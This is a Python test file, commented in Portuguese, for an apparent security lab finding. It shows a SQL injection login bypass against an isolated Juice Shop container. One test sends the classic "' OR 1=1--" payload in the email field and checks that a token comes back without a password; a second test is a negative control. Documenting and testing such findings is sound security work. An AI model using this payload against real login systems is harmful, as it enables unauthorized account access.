"""LAB-001: bypass de login do Juice Shop por SQL injection no campo email.

Achado documentado em lab/findings/LAB-001.md (ASVS V5.3.4). Reprodução contra o container
isolado (lab_net, sem saída à internet); nenhuma rede de terceiros é tocada (FR-LAB-04).
"""

import httpx

LOGIN = "/rest/user/login"
PAYLOAD = "' OR 1=1--"  # payload clássico de bypass de autenticação por SQLi


def test_a_classic_sqli_payload_in_email_authenticates_without_a_valid_password(
    client: httpx.Client,
) -> None:
    """Impacto demonstrado: o servidor autentica e devolve um token, sem senha correta."""
    response = client.post(LOGIN, json={"email": PAYLOAD, "password": "qualquer-coisa"})
    assert response.status_code == 200, (
        "esperava autenticação bem-sucedida via SQL injection (comportamento vulnerável "
        f"conhecido do Juice Shop); recebi {response.status_code}: {response.text[:200]}"
    )
    body = response.json()
    assert "authentication" in body and body["authentication"].get("token"), (
        "esperava um token de autenticação emitido sem credencial válida"
    )


def test_a_request_without_any_payload_is_correctly_rejected(client: httpx.Client) -> None:
    """Controle negativo: sem payload, a tentativa falha normalmente (não é um teste frouxo)."""
    response = client.post(LOGIN, json={"email": "nao-existe@example.test", "password": "errada"})
    assert response.status_code != 200
